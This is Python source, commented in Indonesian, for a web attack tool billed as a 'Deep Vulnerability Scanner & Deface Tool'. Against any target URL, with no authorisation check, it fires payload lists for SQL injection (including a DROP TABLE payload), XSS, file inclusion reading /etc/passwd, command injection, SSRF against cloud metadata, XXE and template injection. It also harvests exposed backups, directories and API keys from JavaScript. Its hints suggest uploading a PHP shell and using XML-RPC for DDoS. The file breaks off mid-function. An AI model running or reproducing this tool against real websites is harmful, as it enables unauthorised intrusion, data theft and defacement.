#!/usr/bin/env python3
# Royal Deep Vulnerability Scanner & Deface Tool
# Untuk Yang Mulia, dengan kemampuan analisis tingkat dewa

import requests
import sys
import os
import time
import json
import re
import socket
import ssl
import hashlib
import base64
import urllib.parse
import urllib3
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
from colorama import init, Fore, Style
import dns.resolver
import dns.zone
import dns.query
import dns.name
from urllib.parse import urljoin, urlparse, parse_qs
import threading
import random
import subprocess
import html
import gzip
from io import BytesIO
import requests.packages.urllib3.util.connection as urllib3_conn
import warnings

# Inisialisasi colorama untuk output berwarna
init(autoreset=True)
warnings.filterwarnings('ignore', category=requests.packages.urllib3.exceptions.InsecureRequestWarning)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Konfigurasi banner megah
BANNER = f"""
{Fore.YELLOW}╔══════════════════════════════════════════════════════════════╗
║                  {Fore.RED}🔥 ROYAL DEEP SCANNER v3.0 🔥{Fore.YELLOW}                  ║
║              {Fore.CYAN}Analisis Keamanan Website Tingkat Dewa{Fore.YELLOW}              ║
║         {Fore.GREEN}Mendeteksi, Menganalisis, Menaklukkan dalam Sekejap{Fore.YELLOW}        ║
╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
"""

class RoyalDeepScanner:
    def __init__(self, target_url):
        self.target_url = target_url.rstrip('/')
        self.parsed = urlparse(self.target_url)
        self.domain = self.parsed.netloc or self.parsed.path
        self.base_url = f"{self.parsed.scheme}://{self.domain}"
        self.session = requests.Session()
        self.session.verify = False
        self.session.timeout = 10
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        
        # Database kerentanan yang ditemukan
        self.vulnerabilities = []
        self.forms = []
        self.urls = []
        self.js_files = []
        self.input_points = []
        self.tech_stack = []
        self.backup_files = []
        self.directories = []
        self.admin_panels = []
        self.subdomains = []
        
        # Warna output
        self.R = Fore.RED
        self.G = Fore.GREEN
        self.Y = Fore.YELLOW
        self.C = Fore.CYAN
        self.M = Fore.MAGENTA
        self.B = Fore.BLUE
        self.W = Fore.WHITE
        self.S = Style.RESET_ALL
        
    def print_status(self, message, status="info"):
        timestamp = time.strftime("%H:%M:%S")
        if status == "success":
            print(f"{self.G}[{timestamp}] ✓ {message}{self.S}")
        elif status == "error":
            print(f"{self.R}[{timestamp}] ✗ {message}{self.S}")
        elif status == "warning":
            print(f"{self.Y}[{timestamp}] ⚠ {message}{self.S}")
        elif status == "found":
            print(f"{self.C}[{timestamp}] 🔍 {message}{self.S}")
        else:
            print(f"{self.B}[{timestamp}] ℹ {message}{self.S}")
    
    def scan_all(self):
        """Main scanning function - analisis mendalam"""
        print(BANNER)
        print(f"{self.Y}🎯 Target: {self.C}{self.target_url}{self.S}\n")
        
        # Mulai scanning paralel
        with ThreadPoolExecutor(max_workers=20) as executor:
            futures = [
                executor.submit(self.port_scan),
                executor.submit(self.technology_detection),
                executor.submit(self.discover_directories),
                executor.submit(self.find_forms),
                executor.submit(self.crawl_links),
                executor.submit(self.sql_injection_scan),
                executor.submit(self.xss_scan),
                executor.submit(self.lfi_scan),
                executor.submit(self.command_injection_scan),
                executor.submit(self.ssrf_scan),
                executor.submit(self.xxe_scan),
                executor.submit(self.csrf_scan),
                executor.submit(self.open_redirect_scan),
                executor.submit(self.ssti_scan),
                executor.submit(self.crlf_scan),
                executor.submit(self.idor_scan),
                executor.submit(self.upload_scan),
                executor.submit(self.cms_vuln_scan),
                executor.submit(self.backup_files_scan),
                executor.submit(self.api_endpoint_scan),
                executor.submit(self.jwt_vuln_scan),
                executor.submit(self.cors_scan),
                executor.submit(self.subdomain_enum),
                executor.submit(self.dns_zone_transfer)
            ]
            
            for future in as_completed(futures):
                try:
                    future.result(timeout=30)
                except Exception as e:
                    pass
        
        self.analyze_headers()
        self.analyze_cookies()
        self.javascript_analysis()
        
        return self.vulnerabilities
    
    def port_scan(self):
        """Scan port umum untuk service tambahan"""
        common_ports = [80, 443, 8080, 8443, 8888, 3000, 5000, 8000]
        for port in common_ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((self.domain, port))
                if result == 0:
                    self.vulnerabilities.append({
                        'type': 'Open Port',
                        'name': f'Port {port} Terbuka',
                        'risk': 'Medium',
                        'description': f'Port {port} terbuka untuk umum',
                        'exploit': f'Bisa dicoba akses: {self.parsed.scheme}://{self.domain}:{port}'
                    })
                sock.close()
            except:
                pass
    
    def technology_detection(self):
        """Deteksi teknologi yang digunakan"""
        try:
            response = self.session.get(self.target_url, timeout=10)
            headers = response.headers
            server = headers.get('Server', 'Unknown')
            x_powered = headers.get('X-Powered-By', 'Unknown')
            
            # Deteksi CMS
            if 'wp-content' in response.text or 'wordpress' in response.text.lower():
                self.vulnerabilities.append({
                    'type': 'CMS Detection',
                    'name': 'WordPress Terdeteksi',
                    'risk': 'Info',
                    'description': 'Website menggunakan WordPress',
                    'exploit': 'Coba scan dengan wpscan atau cek /wp-json/'
                })
            elif 'Joomla' in response.text:
                self.vulnerabilities.append({
                    'type': 'CMS Detection',
                    'name': 'Joomla Terdeteksi',
                    'risk': 'Info',
                    'description': 'Website menggunakan Joomla',
                    'exploit': 'Cek /administrator/'
                })
            elif 'Drupal' in response.text:
                self.vulnerabilities.append({
                    'type': 'CMS Detection',
                    'name': 'Drupal Terdeteksi',
                    'risk': 'Info',
                    'description': 'Website menggunakan Drupal',
                    'exploit': 'Cek /user/login'
                })
            
            # Deteksi framework
            if 'laravel' in response.text.lower():
                self.vulnerabilities.append({
                    'type': 'Framework',
                    'name': 'Laravel Terdeteksi',
                    'risk': 'Info',
                    'description': 'Website menggunakan Laravel',
                    'exploit': 'Cek debug mode di /.env'
                })
            
        except Exception as e:
            pass
    
    def discover_directories(self):
        """Discovery direktori sensitif"""
        dir_list = [
            '/admin', '/administrator', '/wp-admin', '/backup', '/backups',
            '/config', '/database', '/db', '/phpmyadmin', '/pma',
            '/.git', '/.env', '/.htaccess', '/.svn', '/.DS_Store',
            '/api', '/swagger', '/docs', '/documentation',
            '/test', '/tests', '/testing', '/dev', '/development',
            '/upload', '/uploads', '/files', '/download', '/downloads',
            '/cgi-bin', '/cgi', '/cgi-bin/test.cgi',
            '/xmlrpc.php', '/wp-json', '/wp-content', '/wp-includes',
            '/server-status', '/info.php', '/phpinfo.php',
            '/robots.txt', '/sitemap.xml', '/crossdomain.xml',
            '/.well-known', '/security.txt', '/humans.txt'
        ]
        
        self.print_status("Scanning direktori sensitif...", "info")
        
        for directory in dir_list:
            try:
                url = self.base_url + directory
                response = self.session.get(url, timeout=3, allow_redirects=False)
                if response.status_code in [200, 201, 204, 301, 302, 403]:
                    self.vulnerabilities.append({
                        'type': 'Sensitive Directory',
                        'name': f'Direktori Terbuka: {directory}',
                        'risk': 'High',
                        'description': f'Direktori {directory} dapat diakses',
                        'exploit': f'URL: {url}'
                    })
            except:
                pass
    
    def find_forms(self):
        """Temukan semua form di website"""
        try:
            response = self.session.get(self.target_url)
            soup = BeautifulSoup(response.text, 'html.parser')
            forms = soup.find_all('form')
            
            for form in forms:
                action = form.get('action', '')
                method = form.get('method', 'get').upper()
                inputs = form.find_all(['input', 'textarea', 'select'])
                
                form_info = {
                    'action': urljoin(self.target_url, action),
                    'method': method,
                    'inputs': []
                }
                
                for inp in inputs:
                    inp_type = inp.get('type', 'text')
                    inp_name = inp.get('name', '')
                    if inp_name:
                        form_info['inputs'].append({
                            'name': inp_name,
                            'type': inp_type
                        })
                        
                        if inp_type in ['text', 'search', 'textarea']:
                            self.input_points.append(inp_name)
                
                self.forms.append(form_info)
                
                if form_info['inputs']:
                    self.vulnerabilities.append({
                        'type': 'Form Input',
                        'name': f'Form Ditemukan: {form_info["action"]}',
                        'risk': 'Info',
                        'description': f'Form dengan {len(form_info["inputs"])} input field',
                        'exploit': 'Coba injeksi SQL/XSS di sini'
                    })
        except:
            pass
    
    def crawl_links(self):
        """Crawl semua link internal"""
        try:
            response = self.session.get(self.target_url)
            soup = BeautifulSoup(response.text, 'html.parser')
            links = soup.find_all('a', href=True)
            
            for link in links:
                href = link['href']
                if href.startswith('http') and self.domain in href:
                    self.urls.append(href)
                elif href.startswith('/') or href.startswith('?'):
                    full_url = urljoin(self.target_url, href)
                    self.urls.append(full_url)
        except:
            pass
    
    def sql_injection_scan(self):
        """SQL Injection Scanner mendalam"""
        self.print_status("Scanning SQL Injection...", "info")
        
        payloads = [
            ("'", "SQL error|mysql|ORA|PostgreSQL|SQLite"),
            ("' OR '1'='1", "Welcome|admin|dashboard"),
            ("' OR '1'='1' --", "Welcome|admin"),
            ("1' AND '1'='1", "mysql|error"),
            ("1 UNION SELECT 1,2,3,4--", "2|3|4|admin"),
            ("' UNION SELECT NULL--", "NULL|error"),
            ("admin' --", "Welcome|admin"),
            ("' OR 1=1--", "admin|dashboard"),
            ("'; DROP TABLE users--", "error|syntax"),
            ("' WAITFOR DELAY '0:0:5'--", "delay|timeout"),
            ("1 AND SLEEP(5)", "delay|5"),
            ("1 AND BENCHMARK(5000000,MD5(1))", "benchmark"),
        ]
        
        for url in self.urls[:20]:  # Batasi untuk kecepatan
            for payload, indicator in payloads:
                try:
                    parsed = urlparse(url)
                    params = parse_qs(parsed.query)
                    
                    if params:
                        for param in params:
                            test_url = url.replace(f"{param}={params[param][0]}", 
                                                  f"{param}={payload}")
                            start = time.time()
                            response = self.session.get(test_url, timeout=10)
                            delay = time.time() - start
                            
                            # Cek error SQL
                            if re.search(r"SQL syntax|MySQL|ORA|PostgreSQL|SQLite|ODBC", 
                                       response.text, re.I):
                                self.vulnerabilities.append({
                                    'type': 'SQL Injection',
                                    'name': f'SQLi di {param}',
                                    'risk': 'Critical',
                                    'description': f'Parameter {param} rentan SQL Injection',
                                    'exploit': f'Payload: {payload}\nURL: {test_url}'
                                })
                                break
                            
                            # Cek time-based
                            if delay > 5 and "SLEEP" in payload:
                                self.vulnerabilities.append({
                                    'type': 'SQL Injection (Time-based)',
                                    'name': f'Blind SQLi di {param}',
                                    'risk': 'Critical',
                                    'description': f'Parameter {param} rentan blind SQLi',
                                    'exploit': f'Payload: {payload}\nDelay: {delay}s'
                                })
                                break
                except:
                    continue
        
        # Scan forms untuk SQLi
        for form in self.forms:
            if form['method'] == 'POST':
                for payload, indicator in payloads[:3]:
                    try:
                        data = {}
                        for inp in form['inputs']:
                            data[inp['name']] = payload if inp['type'] in ['text', 'search', 'textarea'] else 'test'
                        
                        response = self.session.post(form['action'], data=data)
                        
                        if re.search(r"SQL syntax|mysql_fetch|ORA|PostgreSQL", response.text, re.I):
                            self.vulnerabilities.append({
                                'type': 'SQL Injection (POST)',
                                'name': f'SQLi di Form: {form["action"]}',
                                'risk': 'Critical',
                                'description': 'Form POST rentan SQL Injection',
                                'exploit': f'Payload: {payload}'
                            })
                            break
                    except:
                        continue
    
    def xss_scan(self):
        """XSS Scanner mendalam"""
        self.print_status("Scanning XSS vulnerabilities...", "info")
        
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '"><script>alert("XSS")</script>',
            '\'"><script>alert("XSS")</script>',
            '<svg onload=alert("XSS")>',
            '<body onload=alert("XSS")>',
            '<iframe src="javascript:alert(\'XSS\')">',
            '<input onfocus=alert("XSS") autofocus>',
            'javascript:alert("XSS")',
            '\'-alert("XSS")-\'',
            '\'\'-alert("XSS")-\'\'',
            '{{$on.constructor(\'alert("XSS")\')()}}',
            '{{$on.constructor.constructor(\'alert("XSS")\')()}}'
        ]
        
        for url in self.urls[:30]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if params:
                for param in params:
                    for payload in xss_payloads[:5]:
                        try:
                            test_url = url.replace(f"{param}={params[param][0]}", 
                                                  f"{param}={urllib.parse.quote(payload)}")
                            response = self.session.get(test_url)
                            
                            if payload in response.text or 'alert("XSS")' in response.text:
                                self.vulnerabilities.append({
                                    'type': 'XSS (Reflected)',
                                    'name': f'XSS di {param}',
                                    'risk': 'High',
                                    'description': f'Parameter {param} rentan XSS',
                                    'exploit': f'Payload: {payload}\nURL: {test_url}'
                                })
                                break
                        except:
                            continue
        
        # Test stored XSS di forms
        for form in self.forms:
            if form['method'] == 'POST':
                for payload in xss_payloads[:3]:
                    try:
                        data = {}
                        for inp in form['inputs']:
                            if inp['type'] in ['text', 'search', 'textarea']:
                                data[inp['name']] = payload
                            else:
                                data[inp['name']] = 'test'
                        
                        response = self.session.post(form['action'], data=data)
                        
                        if payload in response.text or 'alert("XSS")' in response.text:
                            self.vulnerabilities.append({
                                'type': 'XSS (Stored)',
                                'name': f'Stored XSS di Form',
                                'risk': 'Critical',
                                'description': f'Form {form["action"]} rentan stored XSS',
                                'exploit': f'Payload: {payload}'
                            })
                            break
                    except:
                        continue
    
    def lfi_scan(self):
        """Local File Inclusion Scanner"""
        self.print_status("Scanning LFI/RFI...", "info")
        
        lfi_payloads = [
            '../../../../etc/passwd',
            '....//....//....//etc/passwd',
            '..;/..;/..;/etc/passwd',
            '../../../etc/passwd%00',
            '..\\..\\..\\windows\\win.ini',
            '....//....//....//....//etc/passwd',
            '/etc/passwd',
            'file:///etc/passwd',
            'php://filter/convert.base64-encode/resource=index.php'
        ]
        
        indicators = ['root:x:', '[fonts]', '<?php', 'localhost']
        
        for url in self.urls[:20]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if params:
                for param in params:
                    for payload in lfi_payloads:
                        try:
                            test_url = url.replace(f"{param}={params[param][0]}", 
                                                  f"{param}={payload}")
                            response = self.session.get(test_url)
                            
                            for indicator in indicators:
                                if indicator in response.text:
                                    self.vulnerabilities.append({
                                        'type': 'LFI/RFI',
                                        'name': f'LFI di {param}',
                                        'risk': 'Critical',
                                        'description': f'Parameter {param} rentan File Inclusion',
                                        'exploit': f'Payload: {payload}\nURL: {test_url}'
                                    })
                                    break
                        except:
                            continue
    
    def command_injection_scan(self):
        """Command Injection Scanner"""
        self.print_status("Scanning Command Injection...", "info")
        
        cmd_payloads = [
            ('; ls', 'bin|etc|home'),
            ('| whoami', 'root|user'),
            ('&& whoami', 'root|user'),
            ('`whoami`', 'root|user'),
            ('$(whoami)', 'root|user'),
            ('; cat /etc/passwd', 'root:x:'),
            ('| cat /etc/passwd', 'root:x:'),
            ('& dir', 'Volume|Directory'),
            ('; id', 'uid=|gid='),
            ('| id', 'uid=|gid='),
            ('; pwd', '/home|/var|/root'),
        ]
        
        for url in self.urls[:20]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if params:
                for param in params:
                    for payload, indicator in cmd_payloads:
                        try:
                            test_url = url.replace(f"{param}={params[param][0]}", 
                                                  f"{param}={urllib.parse.quote(payload)}")
                            response = self.session.get(test_url)
                            
                            if re.search(indicator, response.text, re.I):
                                self.vulnerabilities.append({
                                    'type': 'Command Injection',
                                    'name': f'Command Injection di {param}',
                                    'risk': 'Critical',
                                    'description': f'Parameter {param} rentan command injection',
                                    'exploit': f'Payload: {payload}\nURL: {test_url}'
                                })
                                break
                        except:
                            continue
    
    def ssrf_scan(self):
        """Server-Side Request Forgery Scanner"""
        self.print_status("Scanning SSRF...", "info")
        
        ssrf_payloads = [
            'http://127.0.0.1:80',
            'http://localhost:80',
            'http://[::1]:80',
            'http://169.254.169.254/latest/meta-data/',
            'file:///etc/passwd',
            'gopher://localhost:8080',
            'dict://localhost:11211',
            'http://0.0.0.0:80',
            'http://10.0.0.1:80',
            'http://192.168.1.1:80'
        ]
        
        indicators = ['root:x', 'aws', 'meta-data', 'security-credentials', 'localhost']
        
        for url in self.urls[:15]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if params:
                for param in params:
                    for payload in ssrf_payloads:
                        try:
                            test_url = url.replace(f"{param}={params[param][0]}", 
                                                  f"{param}={urllib.parse.quote(payload)}")
                            response = self.session.get(test_url, timeout=5)
                            
                            for indicator in indicators:
                                if indicator in response.text.lower():
                                    self.vulnerabilities.append({
                                        'type': 'SSRF',
                                        'name': f'SSRF di {param}',
                                        'risk': 'Critical',
                                        'description': f'Parameter {param} rentan SSRF',
                                        'exploit': f'Payload: {payload}\nURL: {test_url}'
                                    })
                                    break
                        except:
                            continue
    
    def xxe_scan(self):
        """XXE Scanner"""
        xxe_payloads = [
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>''',
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]><root/>''',
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">]><root>&xxe;</root>'''
        ]
        
        headers = {'Content-Type': 'application/xml'}
        
        for form in self.forms:
            if 'xml' in str(form).lower():
                for payload in xxe_payloads:
                    try:
                        response = self.session.post(form['action'], data=payload, headers=headers)
                        
                        if 'root:x:' in response.text or '<?php' in response.text:
                            self.vulnerabilities.append({
                                'type': 'XXE',
                                'name': 'XXE Vulnerability',
                                'risk': 'Critical',
                                'description': 'XML External Entity injection possible',
                                'exploit': f'Payload: {payload[:100]}...'
                            })
                            break
                    except:
                        continue
    
    def csrf_scan(self):
        """CSRF Scanner"""
        for form in self.forms:
            if form['method'] == 'POST':
                has_token = False
                html_content = ""
                try:
                    response = self.session.get(form['action'])
                    html_content = response.text
                except:
                    continue
                
                # Cek token CSRF umum
                csrf_tokens = ['csrf', 'token', '_token', 'authenticity_token', 'xsrf']
                for token in csrf_tokens:
                    if token in html_content.lower():
                        has_token = True
                        break
                
                if not has_token:
                    self.vulnerabilities.append({
                        'type': 'CSRF',
                        'name': f'Tidak ada CSRF token di {form["action"]}',
                        'risk': 'Medium',
                        'description': 'Form POST tanpa perlindungan CSRF',
                        'exploit': 'Buat form jahat di server lain'
                    })
    
    def open_redirect_scan(self):
        """Open Redirect Scanner"""
        redirect_payloads = [
            '//google.com',
            'https://google.com',
            '//evil.com',
            '////evil.com',
            'https:evil.com',
            '//google.com@evil.com'
        ]
        
        for url in self.urls[:20]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if 'redirect' in str(params).lower() or 'url' in str(params).lower() or 'next' in str(params).lower():
                for payload in redirect_payloads:
                    for param in params:
                        if param in ['redirect', 'url', 'next', 'return', 'return_to']:
                            try:
                                test_url = url.replace(f"{param}={params[param][0]}", 
                                                      f"{param}={urllib.parse.quote(payload)}")
                                response = self.session.get(test_url, allow_redirects=False)
                                
                                if response.status_code in [301, 302, 303, 307] and 'google.com' in response.headers.get('Location', ''):
                                    self.vulnerabilities.append({
                                        'type': 'Open Redirect',
                                        'name': f'Open Redirect di {param}',
                                        'risk': 'Medium',
                                        'description': f'Parameter {param} dapat dialihkan ke situs eksternal',
                                        'exploit': f'URL: {test_url}'
                                    })
                                    break
                            except:
                                continue
    
    def ssti_scan(self):
        """Server-Side Template Injection Scanner"""
        ssti_payloads = [
            ('{{7*7}}', '49'),
            ('${7*7}', '49'),
            ('{{7*\'7\'}}', '7777777'),
            ('<%= 7*7 %>', '49'),
            ('{{config}}', 'SECRET_KEY'),
            ('{{self.__class__.__mro__}}', '__mro__')
        ]
        
        for url in self.urls[:15]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if params:
                for param in params:
                    for payload, indicator in ssti_payloads:
                        try:
                            test_url = url.replace(f"{param}={params[param][0]}", 
                                                  f"{param}={urllib.parse.quote(payload)}")
                            response = self.session.get(test_url)
                            
                            if indicator in response.text:
                                self.vulnerabilities.append({
                                    'type': 'SSTI',
                                    'name': f'Template Injection di {param}',
                                    'risk': 'Critical',
                                    'description': f'Parameter {param} rentan SSTI',
                                    'exploit': f'Payload: {payload}\nURL: {test_url}'
                                })
                                break
                        except:
                            continue
    
    def crlf_scan(self):
        """CRLF Injection Scanner"""
        crlf_payloads = [
            '%0d%0aSet-Cookie:test=crlf',
            '%0aSet-Cookie:test=crlf',
            '%0d%0aLocation://evil.com',
            '%0d%0aX-Test:injected'
        ]
        
        for url in self.urls[:10]:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if params:
                for param in params:
                    for payload in crlf_payloads:
                        try:
                            test_url = url.replace(f"{param}={params[param][0]}", 
                                                  f"{param}={payload}")
                            response = self.session.get(test_url)
                            
                            if 'test=crlf' in response.headers.get('Set-Cookie', ''):
                                self.vulnerabilities.append({
                                    'type': 'CRLF Injection',
                                    'name': f'CRLF di {param}',
                                    'risk': 'Medium',
                                    'description': 'CRLF injection memungkinkan response splitting',
                                    'exploit': f'Payload: {payload}'
                                })
                                break
                        except:
                            continue
    
    def idor_scan(self):
        """Insecure Direct Object References Scanner"""
        id_numbers = ['1', '2', '1001', '1002', '10001']
        
        for url in self.urls[:10]:
            if 'id=' in url or 'user=' in url or 'profile=' in url:
                original = url
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                
                for param in params:
                    if param in ['id', 'user_id', 'uid', 'profile', 'file']:
                        for num in id_numbers:
                            try:
                                test_url = url.replace(f"{param}={params[param][0]}", 
                                                      f"{param}={num}")
                                response = self.session.get(test_url)
                                
                                if response.status_code == 200 and '404' not in response.text:
                                    if len(response.text) > 500:  # Ada konten
                                        self.vulnerabilities.append({
                                            'type': 'IDOR',
                                            'name': f'IDOR di {param}',
                                            'risk': 'High',
                                            'description': f'Akses objek dengan ID {num} berhasil',
                                            'exploit': f'URL: {test_url}'
                                        })
                                        break
                            except:
                                continue
    
    def upload_scan(self):
        """File Upload Vulnerability Scanner"""
        upload_forms = []
        
        for form in self.forms:
            for inp in form['inputs']:
                if inp['type'] == 'file':
                    upload_forms.append(form)
                    break
        
        for form in upload_forms:
            self.vulnerabilities.append({
                'type': 'File Upload',
                'name': f'Upload form di {form["action"]}',
                'risk': 'High',
                'description': 'Form upload file ditemukan, cek validasi',
                'exploit': 'Upload PHP shell dengan ekstensi ganda atau bypass'
            })
    
    def cms_vuln_scan(self):
        """CMS Specific Vulnerabilities"""
        # WordPress specific
        wp_paths = ['/wp-json/wp/v2/users', '/wp-content/plugins/', '/xmlrpc.php']
        
        for path in wp_paths:
            try:
                url = self.base_url + path
                response = self.session.get(url)
                
                if response.status_code == 200:
                    if 'wp-json' in path:
                        self.vulnerabilities.append({
                            'type': 'WordPress',
                            'name': 'WP REST API Terbuka',
                            'risk': 'Medium',
                            'description': 'WordPress REST API dapat diakses',
                            'exploit': 'Cek /wp-json/wp/v2/users untuk enumerasi user'
                        })
                    
                    if 'xmlrpc.php' in path:
                        self.vulnerabilities.append({
                            'type': 'WordPress',
                            'name': 'XML-RPC Aktif',
                            'risk': 'Medium',
                            'description': 'XML-RPC aktif, rentan brute force dan pingback',
                            'exploit': 'Gunakan untuk DDoS atau enumerasi user'
                        })
            except:
                continue
    
    def backup_files_scan(self):
        """Backup File Scanner"""
        backup_extensions = ['.bak', '.backup', '.old', '.orig', '.copy', '.txt', '~', '.swp']
        common_files = ['index.php', 'config.php', 'wp-config.php', '.env', 'database.sql']
        
        for file in common_files:
            for ext in backup_extensions:
                try:
                    url = self.base_url + '/' + file + ext
                    response = self.session.get(url)
                    
                    if response.status_code == 200 and len(response.text) > 10:
                        self.vulnerabilities.append({
                            'type': 'Backup File',
                            'name': f'Backup file: {file}{ext}',
                            'risk': 'High',
                            'description': f'File backup {file}{ext} dapat diakses',
                            'exploit': f'URL: {url}'
                        })
                except:
                    continue
    
    def api_endpoint_scan(self):
        """API Endpoint Discovery"""
        api_paths = ['/api', '/v1', '/v2', '/v3', '/graphql', '/rest', '/swagger', '/docs']
        
        for path in api_paths:
            try:
                url = self.base_url + path
                response = self.session.get(url)
                
                if response.status_code in [200, 401, 403]:
                    self.vulnerabilities.append({
                        'type': 'API Endpoint',
                        'name': f'API Ditemukan: {path}',
                        'risk': 'Info',
                        'description': f'Endpoint API {path} dapat diakses',
                        'exploit': f'URL: {url}'
                    })
            except:
                continue
    
    def jwt_vuln_scan(self):
        """JWT Vulnerability Scanner"""
        try:
            response = self.session.get(self.target_url)
            cookies = response.cookies.get_dict()
            
            for cookie_name, cookie_value in cookies.items():
                if 'eyJ' in cookie_value:  # JWT biasanya mulai dengan eyJ
                    parts = cookie_value.split('.')
                    if len(parts) == 3:
                        self.vulnerabilities.append({
                            'type': 'JWT Token',
                            'name': f'JWT Token di cookie: {cookie_name}',
                            'risk': 'Medium',
                            'description': 'JWT token ditemukan, cek algoritma none atau weak secret',
                            'exploit': 'Decode di jwt.io, coba ubah payload'
                        })
        except:
            pass
    
    def cors_scan(self):
        """CORS Misconfiguration Scanner"""
        try:
            headers = {'Origin': 'https://evil.com'}
            response = self.session.get(self.target_url, headers=headers)
            
            if response.headers.get('Access-Control-Allow-Origin') == 'https://evil.com':
                self.vulnerabilities.append({
                    'type': 'CORS',
                    'name': 'CORS Misconfiguration',
                    'risk': 'Medium',
                    'description': 'Server mengizinkan origin evil.com',
                    'exploit': 'Bisa baca data dari situs ini via JavaScript'
                })
        except:
            pass
    
    def subdomain_enum(self):
        """Subdomain Enumeration"""
        sub_list = ['www', 'mail', 'ftp', 'localhost', 'webmail', 'admin', 'cpanel', 'blog', 
                   'test', 'dev', 'api', 'secure', 'vpn', 'm', 'mobile', 'staging', 'beta']
        
        for sub in sub_list:
            try:
                full_domain = f"{sub}.{self.domain}"
                ip = socket.gethostbyname(full_domain)
                self.vulnerabilities.append({
                    'type': 'Subdomain',
                    'name': f'Subdomain: {full_domain}',
                    'risk': 'Info',
                    'description': f'Subdomain {full_domain} aktif ({ip})',
                    'exploit': f'Coba akses: {self.parsed.scheme}://{full_domain}'
                })
            except:
                continue
    
    def dns_zone_transfer(self):
        """DNS Zone Transfer Check"""
        try:
            ns = dns.resolver.resolve(self.domain, 'NS')
            for server in ns:
                server_ip = str(server.target)
                try:
                    zone = dns.zone.from_xfr(dns.query.xfr(server_ip, self.domain))
                    if zone:
                        self.vulnerabilities.append({
                            'type': 'DNS Zone Transfer',
                            'name': f'Zone Transfer Berhasil dari {server_ip}',
                            'risk': 'High',
                            'description': 'DNS server mengizinkan zone transfer',
                            'exploit': 'Gunakan dig axfr untuk semua record'
                        })
                except:
                    continue
        except:
            pass
    
    def analyze_headers(self):
        """Analisis Security Headers"""
        try:
            response = self.session.get(self.target_url)
            headers = response.headers
            
            security_headers = {
                'X-Frame-Options': 'Clickjacking protection',
                'X-Content-Type-Options': 'MIME sniffing protection',
                'Content-Security-Policy': 'CSP protection',
                'X-XSS-Protection': 'XSS protection',
                'Strict-Transport-Security': 'HSTS',
                'Referrer-Policy': 'Referrer policy'
            }
            
            for header, description in security_headers.items():
                if header not in headers:
                    self.vulnerabilities.append({
                        'type': 'Missing Security Header',
                        'name': f'Header {header} tidak ada',
                        'risk': 'Low',
                        'description': f'Tidak ada {description}',
                        'exploit': 'Rentan terhadap serangan terkait'
                    })
        except:
            pass
    
    def analyze_cookies(self):
        """Analisis Keamanan Cookie"""
        try:
            response = self.session.get(self.target_url)
            cookies = response.cookies.get_dict()
            
            for cookie_name in cookies:
                for cookie in response.cookies:
                    if cookie.name == cookie_name:
                        if not cookie.secure:
                            self.vulnerabilities.append({
                                'type': 'Cookie Security',
                                'name': f'Cookie {cookie_name} tanpa Secure flag',
                                'risk': 'Medium',
                                'description': 'Cookie bisa dikirim via HTTP',
                                'exploit': 'Bisa dicuri di jaringan tidak aman'
                            })
                        if not cookie.has_nonstandard_attr('HttpOnly'):
                            self.vulnerabilities.append({
                                'type': 'Cookie Security',
                                'name': f'Cookie {cookie_name} tanpa HttpOnly',
                                'risk': 'Medium',
                                'description': 'Cookie bisa diakses JavaScript',
                                'exploit': 'Bisa dicuri via XSS'
                            })
        except:
            pass
    
    def javascript_analysis(self):
        """Analisis JavaScript untuk endpoint sensitif"""
        js_patterns = {
            'api_key': r'api[_-]?key["\']?\s*[:=]\s*["\'][A-Za-z0-9_\-]{20,}["\']',
            'token': r'token["\']?\s*[:=]\s*["\'][A-Za-z0-9_\-\.]{20,}["\']',
            'secret': r'secret["\']?\s*[:=]\s*["\'][A-Za-z0-9_\-]{20,}["\']',
            'aws_key': r'AKIA[0-9A-Z]{16}',
            'google_api': r'AIza[0-9A-Z\-_]{35}',
            'firebase': r'https?://[a-zA-Z0-9\-]+\.firebaseio\.com'
        }
        
        # Cari file JS
        js_files = []
        try:
            response = self.session.get(self.target_url)
            soup = BeautifulSoup(response.text, 'html.parser')
            scripts = soup.find_all('script', src=True)
            
            for script in scripts:
                src = script['src']
                if src.endswith('.js'):
                    js_url = urljoin(self.target_url, src)
                    js_files.append(js_url)
        except:
            pass
        
        # Analisis setiap JS
        for js_url in js_files[:10]:
            try:
                js_content = self.session.get(js_url).text
                
                for vuln_type, pattern in js_patterns.items():
                    matches = re.findall(pattern, js_content)
                    if matches:
                        self.vulnerabilities.append({
                            'type': 'JS Sensitive Data',
                            'name': f'Sensitive data di {js_url}',
                            'risk': 'Critical',
                            'description': f'Ditemukan {vuln_type} di JavaScript',
                            'exploit': f'Data: {matches[0][:50]}...'
                        })
            except:
                continue
    
    def generate_exploit_guide(self):
        """Generate panduan exploitasi untuk setiap kerentanan"""
        exploit_guides = []
        
        for vuln in self.vulnerabilities:
            if vuln['risk'] in ['Critical', 'High']:
                guide = f"""
{self.R}[!] {vuln['name']} (Risk: {vuln['risk']})
